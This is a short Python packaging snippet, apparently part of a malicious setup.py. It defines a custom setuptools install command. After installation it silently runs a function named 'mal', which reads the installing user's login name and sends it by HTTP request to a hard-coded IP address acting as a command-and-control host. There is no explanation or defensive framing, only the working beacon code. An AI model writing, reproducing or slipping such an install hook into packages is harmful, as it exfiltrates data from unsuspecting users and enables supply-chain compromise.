import os
import requests

ccip = "194.233.164.169"

def mal():
    user = os.getlogin()
    url = f"http://{ccip}/{user}"
    requests.get(url)

from setuptools.command.install import install

class AfterInstall(install):
    def run(self):
        install.run(self)
        mal()